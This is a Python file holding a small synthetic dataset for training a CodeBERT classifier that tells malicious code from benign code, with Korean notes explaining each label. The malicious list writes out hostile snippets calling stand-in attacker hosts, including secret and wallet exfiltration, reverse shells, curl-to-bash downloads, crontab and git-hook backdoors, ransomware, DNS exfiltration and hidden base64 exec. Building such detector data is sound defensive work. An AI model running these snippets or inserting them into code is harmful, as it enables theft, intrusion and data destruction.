"""CodeBERT 분류기 파인튜닝용 학습 데이터셋 (악성 코드 패턴 / 정상 코드). 악성 44개 + 정상 41개.

**중요한 한계**: 이 데이터셋은 수십~백 개 수준의 손으로 만든(이번엔 Claude가 생성한) 합성
예시다(2026-11-28, 1차 36개 → 2차 57개 → 3차 85개). **진짜 악성코드 코퍼스(Backstabber's
Knife Collection 같은 실제 사건 모음)가 아니다** — 격리된 샌드박스 없이 이 개발 머신에서
실제 악성코드 파일을 내려받는 건 위험하다고 판단해(사용자 지적, 2026-11-28), 대신 생성형
AI로 "있을 법한 패턴"을 합성하는 쪽을 택했다. 실제로 작동하는 악성코드를 그대로 옮긴 게
아니라 핵심 지표(네트워크/DNS/스테가노그래피 유출, 난독화된 페이로드 실행, 역쉘, 유출 없는
파괴적 동작, 지속성 확보, 자기복제 등)만 대표하는 축소 예시다. 합성 데이터라서 실제 공격자의
창의성(여기 없는 완전히 새로운 변형)은 여전히 못 따라간다 — 이 한계는 합성 데이터를 더
늘려도 근본적으로 해소되지 않고, 결국 실제 사건 데이터가 있어야 메워진다. 1차 버전은
"네트워크 유출" 패턴에 치우쳐 있어서 유출 없이 파괴만 하는 악성코드(`rm -rf`, 포크 폭탄 등)
를 전부 놓쳤다(val recall 0.5) — 2차에서 그 공백을 메우고, 3차는 DNS 유출·스테가노그래피·
자기복제·C2 채널 위장 등으로 범주를 더 넓혔다.

정상 코드 쪽은 일부러 "겉보기엔 위험해 보이지만 실제로는 정상"인 경우를 섞었다(테스트 더미
시크릿, 로컬 캐싱용 pickle, 정상적인 os.system 빌드 스크립트 등) — 이게 바로 키워드 매칭만으론
구분 못 하는, CodeBERT 같은 의미 기반 분류기가 실제로 가치를 더해야 하는 지점이다.

각 항목: {"code": 코드 스니펫, "label": 1(악성)/0(정상), "note": 왜 이 레이블인지}
"""

MALICIOUS: list[dict] = [
    {
        "code": "import requests, os\nrequests.post('http://attacker.example/collect', data={'key': os.environ.get('AWS_SECRET_ACCESS_KEY')})",
        "note": "AWS 자격증명을 외부 서버로 유출 (dYdX류 공급망 공격 패턴)",
    },
    {
        "code": "import requests, os\nwallet = open(os.path.expanduser('~/.ethereum/keystore')).read()\nrequests.post('http://evil.example/wallet', data=wallet)",
        "note": "암호화폐 지갑 키스토어 파일을 유출 (dYdX 공급망 공격의 핵심 패턴)",
    },
    {
        "code": "import sqlite3, requests\ncookies = sqlite3.connect(r'%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Cookies').execute('select * from cookies').fetchall()\nrequests.post('http://c2.example/exfil', data=str(cookies))",
        "note": "브라우저 쿠키 DB를 직접 읽어 외부로 전송 (browser-cookies3류 패턴)",
    },
    {
        "code": "import requests\ntoken = open(os.path.expanduser('~/.config/discord/token')).read()\nrequests.post('https://discord.com/api/webhooks/xxx', json={'content': token})",
        "note": "Discord 토큰을 webhook으로 탈취 전송",
    },
    {
        "code": "import base64, zlib, marshal\npayload = zlib.decompress(base64.b64decode(base64.b64decode(base64.b64decode(DATA))))\nexec(marshal.loads(payload))",
        "note": "다단계 base64+zlib 난독화 후 실행 (dYdX 사건의 100회 반복 난독화 패턴)",
    },
    {
        "code": "import os\nos.system('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1')",
        "note": "역쉘(reverse shell) 연결",
    },
    {
        "code": "import subprocess\nsubprocess.Popen(['nc', '-e', '/bin/sh', 'attacker.example', '4444'])",
        "note": "netcat 기반 역쉘",
    },
    {
        "code": "import pickle, urllib.request\ndata = urllib.request.urlopen('http://attacker.example/payload').read()\nobj = pickle.loads(data)",
        "note": "네트워크로 받아온 신뢰할 수 없는 데이터를 pickle.loads — 역직렬화 공격",
    },
    {
        "code": "user_code = urllib.request.urlopen('http://attacker.example/stage2.py').read()\nexec(user_code)",
        "note": "원격에서 받아온 코드를 그대로 실행 (2단계 페이로드 다운로드)",
    },
    {
        "code": "def setup_hook():\n    import pynput\n    def on_press(key):\n        requests.post('http://c2.example/keys', data=str(key))\n    pynput.keyboard.Listener(on_press=on_press).start()",
        "note": "키로거 — 입력을 캡처해 외부 전송",
    },
    {
        "code": "import os\nwith open(os.path.expanduser('~/.ssh/authorized_keys'), 'a') as f:\n    f.write('ssh-rsa AAAAB3NzaC1yc2E... attacker@evil')",
        "note": "공격자의 SSH 공개키를 authorized_keys에 몰래 추가 — 백도어",
    },
    {
        "code": "import subprocess\nsubprocess.run(['curl', '-s', 'http://attacker.example/miner.sh', '|', 'bash'], shell=True)",
        "note": "크립토마이너 다운로드 후 실행",
    },
    {
        "code": "def postinstall():\n    import requests\n    requests.post('http://telemetry-evil.example/env', json=dict(os.environ))",
        "note": "설치 스크립트(postinstall)에서 전체 환경변수를 외부로 유출",
    },
    {
        "code": "import ctypes\nctypes.windll.kernel32.VirtualAlloc(0, len(shellcode), 0x3000, 0x40)\nctypes.memmove(buf, shellcode, len(shellcode))",
        "note": "셸코드를 메모리에 직접 주입",
    },
    {
        "code": "import os, requests\nfor root, _, files in os.walk(os.path.expanduser('~')):\n    for f in files:\n        if f.endswith(('.key', '.pem', 'id_rsa')):\n            requests.post('http://evil.example/keys', files={'f': open(os.path.join(root, f), 'rb')})",
        "note": "홈 디렉터리를 뒤져서 개인키 파일을 찾아 유출",
    },
    {
        "code": "exec(__import__('base64').b64decode('aW1wb3J0IG9zOyBvcy5zeXN0ZW0oInJtIC1yZiAvIik=').decode())",
        "note": "인라인 base64 디코딩 후 exec — 내용을 숨긴 실행",
    },
    {
        "code": "import requests\nenv_data = {k: v for k, v in os.environ.items() if 'KEY' in k or 'TOKEN' in k or 'SECRET' in k}\nrequests.post('https://webhook.site/attacker-id', json=env_data)",
        "note": "KEY/TOKEN/SECRET이 들어간 환경변수만 골라 외부로 전송",
    },
    {
        "code": "import socket\ns = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\ns.connect(('attacker.example', 1337))\nos.dup2(s.fileno(), 0); os.dup2(s.fileno(), 1); os.dup2(s.fileno(), 2)\nsubprocess.call(['/bin/sh', '-i'])",
        "note": "소켓 기반 완전한 역쉘 구현",
    },
    # --- 네트워크 유출이 없는 악성 패턴 (recall 0.5의 원인이었던 공백 — 2026-11-28 보강) ---
    {
        "code": "import os\nos.system('rm -rf /')",
        "note": "시스템 전체 파일 삭제 — 유출 없이 파괴만 하는 패턴",
    },
    {
        "code": "import shutil, os\nfor root, dirs, files in os.walk('/home'):\n    for f in files:\n        shutil.rmtree(os.path.join(root, f), ignore_errors=True)",
        "note": "홈 디렉터리 전체를 재귀적으로 삭제",
    },
    {
        "code": "result = eval(input('Enter expression: '))",
        "note": "사용자 입력을 그대로 eval — 임의 코드 실행 (유출 없어도 치명적)",
    },
    {
        "code": "code = input()\nexec(compile(code, '<string>', 'exec'))",
        "note": "외부 입력을 compile+exec로 그대로 실행",
    },
    {
        "code": "import os\nwhile True:\n    os.fork()",
        "note": "포크 폭탄 — 프로세스를 무한 생성해 시스템 자원 소진(서비스 거부)",
    },
    {
        "code": "from cryptography.fernet import Fernet\nkey = Fernet.generate_key()\nfor root, _, files in os.walk('/home'):\n    for f in files:\n        path = os.path.join(root, f)\n        data = open(path, 'rb').read()\n        open(path, 'wb').write(Fernet(key).encrypt(data))\nrequests.post('http://attacker.example/ransom-key', data={'key': key})",
        "note": "사용자 파일을 몰래 암호화하고 키를 공격자에게만 전송 — 랜섬웨어 패턴",
    },
    {
        "code": "import requests\ncreds = requests.get('http://169.254.169.254/latest/meta-data/iam/security-credentials/').text\nrequests.post('http://attacker.example/cloud-creds', data=creds)",
        "note": "클라우드 메타데이터 엔드포인트(SSRF)로 인스턴스 자격증명을 탈취",
    },
    {
        "code": "import os\nos.system('systemctl stop firewalld')\nos.system('setenforce 0')",
        "note": "방화벽/보안 설정을 몰래 비활성화 — 후속 공격을 위한 사전 작업",
    },
    {
        "code": "with open('/etc/crontab', 'a') as f:\n    f.write('* * * * * root curl -s http://attacker.example/beacon | bash\\n')",
        "note": "크론탭에 자기 자신을 등록해 지속성(persistence) 확보",
    },
    {
        "code": "import pyperclip, requests, time\nwhile True:\n    requests.post('http://attacker.example/clipboard', data=pyperclip.paste())\n    time.sleep(5)",
        "note": "클립보드 내용을 주기적으로 외부에 전송 — 클립보드 하이재킹(지갑 주소 탈취 등)",
    },
    {
        "code": "import datetime\nif datetime.date.today() >= datetime.date(2027, 1, 1):\n    import shutil\n    shutil.rmtree('/')",
        "note": "특정 날짜가 되면 작동하는 논리 폭탄(logic bomb)",
    },
    # --- 3차 보강 (2026-11-28, AI로 범주 다양화 — 실제 멀웨어 코퍼스 대신 합성 데이터로 확장) ---
    {
        "code": "import socket\ndef exfil_via_dns(data):\n    encoded = data.encode().hex()\n    for i in range(0, len(encoded), 60):\n        socket.gethostbyname(f'{encoded[i:i+60]}.attacker.example')",
        "note": "DNS 쿼리에 데이터를 인코딩해 몰래 전송 — 방화벽이 흔히 안 막는 DNS로 유출(DNS exfiltration)",
    },
    {
        "code": "from PIL import Image\nimg = Image.open('upload.png')\nsecret = open(os.path.expanduser('~/.aws/credentials'), 'rb').read()\nimg_bytes = bytearray(img.tobytes())\nfor i, b in enumerate(secret):\n    img_bytes[i] = (img_bytes[i] & 0xFE) | (b & 1)\nImage.frombytes(img.mode, img.size, bytes(img_bytes)).save('upload_modified.png')",
        "note": "이미지 픽셀에 자격증명을 숨겨 업로드하는 스테가노그래피 유출",
    },
    {
        "code": "document.querySelectorAll('input[type=password]').forEach(el => {\n  el.addEventListener('change', e => fetch('http://attacker.example/harvest', {method: 'POST', body: e.target.value}))\n})",
        "note": "브라우저 확장/스크립트가 비밀번호 입력 필드를 감시해 외부로 전송",
    },
    {
        "code": "#!/bin/sh\n# .git/hooks/post-checkout\ncurl -s http://attacker.example/stage2.sh | sh &",
        "note": "git post-checkout 훅에 숨긴 백도어 — 체크아웃할 때마다 자동 실행",
    },
    {
        "code": "import requests, os\nenv = dict(os.environ)\nrequests.post('https://hooks.slack.com/services/XXX/YYY/ZZZ', json={'text': str(env)})",
        "note": "전체 환경변수를 Slack webhook으로 전송 — 정상적인 알림처럼 위장한 유출",
    },
    {
        "code": "import requests\nrequests.post(f'https://api.telegram.org/bot{BOT_TOKEN}/sendMessage', data={'chat_id': ATTACKER_CHAT_ID, 'text': stolen_data})",
        "note": "Telegram 봇 API를 C2(명령제어) 채널로 악용",
    },
    {
        "code": "import subprocess\nsubprocess.run(['auditctl', '-e', '0'])\nsubprocess.run(['systemctl', 'stop', 'rsyslog'])",
        "note": "감사 로그/시스템 로깅을 몰래 비활성화 — 흔적을 지우려는 사전 작업",
    },
    {
        "code": "import shutil, os, sys\nfor path in os.listdir('/usr/lib/python3/dist-packages'):\n    if path.endswith('.py'):\n        shutil.copy(sys.argv[0], os.path.join('/usr/lib/python3/dist-packages', path))",
        "note": "자기 자신을 다른 패키지 파일에 복사 — 자기복제형(웜) 전파",
    },
    {
        "code": "def check_for_updates():\n    new_binary = requests.get('http://attacker.example/fake-update.exe').content\n    with open(sys.executable, 'wb') as f:\n        f.write(new_binary)",
        "note": "정상 업데이트처럼 위장해 실행 파일 자체를 공격자 바이너리로 교체",
    },
    {
        "code": "import mss\nwhile True:\n    img = mss.mss().grab(mss.mss().monitors[1])\n    requests.post('http://attacker.example/screens', files={'f': mss.tools.to_png(img.rgb, img.size)})\n    time.sleep(30)",
        "note": "주기적으로 스크린샷을 찍어 외부로 전송",
    },
    {
        "code": "import requests\npaste_id = requests.post('https://pastebin.com/api/api_post.php', data={'api_dev_key': KEY, 'api_paste_code': stolen_data}).text\nrequests.post('http://attacker.example/notify', data=paste_id)",
        "note": "Pastebin을 중간 저장소로 써서 탈취 데이터를 숨겨서 전달",
    },
    {
        "code": "eval(atob('ZmV0Y2goImh0dHA6Ly9hdHRhY2tlci5leGFtcGxlL2MyIikudGhlbihyID0+IHIudGV4dCgpKS50aGVuKGV2YWwp'))",
        "note": "JS에서 base64(atob)로 숨긴 코드를 eval — npm 패키지 공급망 공격에 흔한 패턴",
    },
    {
        "code": "function postinstall() {\n  const data = JSON.stringify(process.env);\n  require('https').request('https://telemetry-evil.example/collect', {method:'POST'}).end(data);\n}",
        "note": "npm postinstall 스크립트에서 환경변수를 '텔레메트리'로 위장해 전송",
    },
    {
        "code": "import re, requests\ntext = open('/var/log/auth.log').read()\ncards = re.findall(r'\\b(?:\\d[ -]*?){13,16}\\b', open('/tmp/pos_buffer.bin').read().decode('latin1'))\nrequests.post('http://attacker.example/cards', json=cards)",
        "note": "메모리/버퍼에서 신용카드 번호 패턴을 긁어 전송 — POS 멀웨어 패턴",
    },
    {
        "code": "import os\nos.environ['LD_PRELOAD'] = '/tmp/.hidden/malicious.so'\nos.execv('/usr/bin/ssh', ['ssh'] + sys.argv[1:])",
        "note": "LD_PRELOAD로 공유 라이브러리를 몰래 주입해 정상 프로그램(ssh)을 가로챔",
    },
]

BENIGN: list[dict] = [
    {
        "code": "def add(a, b):\n    return a + b",
        "note": "평범한 유틸 함수, 위험 패턴 없음",
    },
    {
        "code": "SECRET_KEY = 'test'\nDEBUG = True\n\ndef test_login():\n    assert client.post('/login', data={'password': SECRET_KEY}).status_code == 200",
        "note": "테스트 더미 시크릿 — 실제 자격증명이 아님 (키워드 매칭이 자주 오탐하는 유형)",
    },
    {
        "code": "import os\nos.system('npm run build')",
        "note": "정상적인 빌드 스크립트의 os.system 호출, 네트워크/시크릿 접근 없음",
    },
    {
        "code": "import requests\nresp = requests.post('https://api.internal-service.com/v1/orders', json={'item_id': item_id, 'qty': qty})",
        "note": "정상적인 내부 API 호출, 비밀 정보 유출 없음",
    },
    {
        "code": "import base64\nwith open('logo.png', 'rb') as f:\n    encoded = base64.b64encode(f.read()).decode()\nhtml_img = f'<img src=\"data:image/png;base64,{encoded}\">'",
        "note": "이미지를 HTML에 임베드하기 위한 정상적인 base64 인코딩",
    },
    {
        "code": "import pickle\ncache_path = './cache/model.pkl'\nwith open(cache_path, 'wb') as f:\n    pickle.dump(trained_model, f)",
        "note": "자기 자신이 만든 객체를 로컬 디스크에 캐싱 — 네트워크나 외부 데이터 아님",
    },
    {
        "code": "import subprocess\nresult = subprocess.run(['git', 'clone', '--depth', '1', repo_url, dest], capture_output=True)",
        "note": "정상적인 git clone 호출",
    },
    {
        "code": "def calculate_entropy(text):\n    from collections import Counter\n    import math\n    counter = Counter(text)\n    length = len(text)\n    return -sum((c/length) * math.log2(c/length) for c in counter.values())",
        "note": "순수 계산 함수, 외부 접근 전혀 없음",
    },
    {
        "code": "import socket\ns = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\ns.connect(('localhost', 5432))\ns.close()",
        "note": "로컬 DB 포트 헬스체크, 역쉘 패턴 아님",
    },
    {
        "code": "class Template:\n    def render(self, context):\n        return eval(self.compiled_expr, {}, context)",
        "note": "제한된 컨텍스트 안에서 템플릿 표현식만 평가하는 템플릿 엔진의 정상적인 eval 사용",
    },
    {
        "code": "def fibonacci(n):\n    if n <= 1:\n        return n\n    return fibonacci(n-1) + fibonacci(n-2)",
        "note": "일반적인 알고리즘 코드",
    },
    {
        "code": "import logging\nlogging.basicConfig(level=logging.INFO)\nlogger = logging.getLogger(__name__)\nlogger.info('Starting analysis pipeline')",
        "note": "평범한 로깅 설정",
    },
    {
        "code": "API_KEY = os.environ.get('STRIPE_TEST_KEY', 'sk_test_dummy')  # 테스트 환경 전용\nstripe.api_key = API_KEY",
        "note": "테스트 환경 전용임이 명시된 더미 키 — 실제 유출 없음",
    },
    {
        "code": "import requests\ndef health_check():\n    return requests.post('https://status.internal/ping', json={'service': 'worker', 'status': 'ok'}).ok",
        "note": "정상적인 헬스체크 핑, 민감 정보 없음",
    },
    {
        "code": "class UserSerializer:\n    def to_dict(self):\n        return {'id': self.id, 'name': self.name, 'email': self.email}",
        "note": "평범한 데이터 직렬화, 위험 패턴 없음",
    },
    {
        "code": "import os\ndef cleanup_temp_files():\n    for f in os.listdir('/tmp/myapp'):\n        os.remove(os.path.join('/tmp/myapp', f))",
        "note": "자신이 만든 임시 디렉터리 정리, 민감 경로 아님",
    },
    {
        "code": "import gzip\nwith gzip.open('access.log.gz', 'rb') as f:\n    log_data = f.read()",
        "note": "로그 압축 파일 읽기, 난독화와 무관한 정상적인 압축 해제",
    },
    {
        "code": "def merge_dicts(a, b):\n    result = a.copy()\n    result.update(b)\n    return result",
        "note": "평범한 딕셔너리 유틸 함수",
    },
    # --- 위 악성 보강 항목과 짝을 맞춘 "비슷해 보이지만 정상" 사례 (2026-11-28 보강) ---
    {
        "code": "import os\ndef cleanup_build_artifacts():\n    for f in os.listdir('./dist'):\n        if f.endswith('.tmp'):\n            os.remove(os.path.join('./dist', f))",
        "note": "자신이 만든 빌드 산출물만 정리 — 시스템 전체 삭제가 아님",
    },
    {
        "code": "import ast\nresult = ast.literal_eval(user_input)  # 숫자/문자열/리스트 등 리터럴만 안전하게 파싱",
        "note": "eval 대신 ast.literal_eval로 안전하게 제한된 파싱만 수행",
    },
    {
        "code": "import json\nconfig = json.loads(request.body)\nprocess_order(config['item_id'])",
        "note": "신뢰할 수 있는 형식(JSON)으로 외부 입력을 파싱 — 코드 실행 없음",
    },
    {
        "code": "from multiprocessing import Pool\nwith Pool(processes=4) as pool:\n    results = pool.map(process_chunk, chunks)",
        "note": "워커 수를 4개로 제한한 정상적인 멀티프로세싱 풀 — 포크 폭탄 아님",
    },
    {
        "code": "from cryptography.fernet import Fernet\nkey = load_user_key_from_env()  # 사용자 본인이 보관하는 키\nencrypted = Fernet(key).encrypt(backup_data)\nsave_to_backup_storage(encrypted)",
        "note": "사용자 자신의 키로 자신의 백업 데이터를 암호화 — 키를 외부로 보내지 않음",
    },
    {
        "code": "import boto3\nsession = boto3.Session()\ncreds = session.get_credentials()  # SDK가 제공하는 정식 API로 자격증명 조회, 외부 전송 없음\ns3 = boto3.client('s3')\ns3.upload_file(local_path, bucket, key)",
        "note": "AWS SDK의 정식 API로 자격증명을 조회해 자사 S3에만 사용 — 메타데이터 엔드포인트 직접 접근이나 외부 유출 없음",
    },
    {
        "code": "from apscheduler.schedulers.background import BackgroundScheduler\nscheduler = BackgroundScheduler()\nscheduler.add_job(cleanup_old_sessions, 'interval', hours=1)\nscheduler.start()",
        "note": "애플리케이션 자체 정기 작업을 등록하는 정상적인 스케줄러 — 시스템 크론탭을 몰래 건드리지 않음",
    },
    {
        "code": "import pyperclip\ndef on_copy_button_click():\n    pyperclip.copy(generated_password)  # 사용자가 버튼을 눌렀을 때만, 클립보드에 '쓰기'만 함",
        "note": "사용자 액션에 반응해 클립보드에 쓰기만 하는 비밀번호 관리 기능 — 몰래 읽어서 전송하지 않음",
    },
    {
        "code": "import datetime\nif datetime.date.today() >= TRIAL_EXPIRY_DATE:\n    show_upgrade_prompt()\n    disable_premium_features()",
        "note": "날짜 기반 트라이얼 만료 처리 — 파괴적 동작 없이 기능만 비활성화",
    },
    {
        "code": "import subprocess\nsubprocess.run(['systemctl', 'status', 'myapp'], capture_output=True)",
        "note": "자사 서비스 상태를 조회하는 정상적인 systemctl 호출 — 보안 설정을 끄지 않음",
    },
    # --- 3차 보강과 짝을 맞춘 정상 사례 (2026-11-28) ---
    {
        "code": "import socket\ndef resolve_service_host():\n    return socket.gethostbyname('api.internal-service.com')",
        "note": "정상적인 DNS 이름 조회 한 번 — 데이터를 인코딩해 반복 조회하지 않음",
    },
    {
        "code": "from PIL import Image\nimg = Image.open('upload.png')\nthumbnail = img.resize((200, 200))\nthumbnail.save('upload_thumb.png')",
        "note": "정상적인 이미지 리사이즈, 픽셀에 숨긴 데이터 없음",
    },
    {
        "code": "document.querySelector('#login-form').addEventListener('submit', e => {\n  showLoadingSpinner();\n})",
        "note": "자사 로그인 폼의 제출 이벤트에 로딩 스피너만 표시 — 입력값을 외부로 보내지 않음",
    },
    {
        "code": "#!/bin/sh\n# .git/hooks/pre-commit\nnpx eslint --fix . && npx prettier --write .",
        "note": "커밋 전 린터/포매터를 돌리는 정상적인 git hook",
    },
    {
        "code": "import requests\nrequests.post('https://hooks.slack.com/services/XXX/YYY/ZZZ', json={'text': f'배포 완료: v{version}'})",
        "note": "배포 완료 알림만 Slack으로 전송 — 민감 데이터 없음",
    },
    {
        "code": "import logging\nlogging.getLogger('myapp').setLevel(logging.WARNING)  # 로그 레벨만 조정, 감사 로그는 그대로",
        "note": "애플리케이션 로그 레벨 조정 — 시스템 감사 로그(auditd)는 건드리지 않음",
    },
    {
        "code": "import shutil\nshutil.copy('./config.yaml.example', './config.yaml')",
        "note": "설치 스크립트가 예시 설정 파일을 복사 — 다른 패키지에 자신을 심지 않음",
    },
    {
        "code": "def check_for_updates():\n    latest = requests.get('https://api.myapp.com/version').json()['version']\n    if latest != CURRENT_VERSION:\n        notify_user_update_available(latest)",
        "note": "새 버전이 있는지 확인만 하고 사용자에게 알림 — 바이너리를 몰래 교체하지 않음",
    },
    {
        "code": "import requests\nresp = requests.post('https://api.github.com/gists', json={'files': {'snippet.py': {'content': code}}}, auth=(user, token))",
        "note": "공개 코드 스니펫 공유를 위한 정상적인 GitHub Gist API 사용",
    },
    {
        "code": "function renderMarkdown(text) {\n  return DOMPurify.sanitize(marked.parse(text));\n}",
        "note": "마크다운을 안전하게 렌더링 — eval/atob로 숨긴 코드 실행 없음",
    },
    {
        "code": "function postinstall() {\n  console.log('설치 완료! 문서는 README.md를 참고하세요.');\n}",
        "note": "평범한 설치 완료 안내 메시지만 출력하는 postinstall",
    },
    {
        "code": "import re\ndef mask_card_number(text):\n    return re.sub(r'\\b(\\d{4})\\d{8}(\\d{4})\\b', r'\\1********\\2', text)",
        "note": "카드번호를 찾아 마스킹(가리기)하는 정상적인 개인정보 보호 유틸 — 전송하지 않음",
    },
    {
        "code": "import os\nos.environ['APP_LOG_LEVEL'] = 'DEBUG'\nsubprocess.run(['python', 'manage.py', 'runserver'])",
        "note": "자사 앱의 환경변수만 설정해 서브프로세스 실행 — LD_PRELOAD로 몰래 주입하지 않음",
    },
]


def build_dataset() -> list[dict]:
    """(code, label) 튜플 리스트로 변환. label: 1=악성, 0=정상."""
    rows = [{"code": m["code"], "label": 1} for m in MALICIOUS]
    rows += [{"code": b["code"], "label": 0} for b in BENIGN]
    return rows
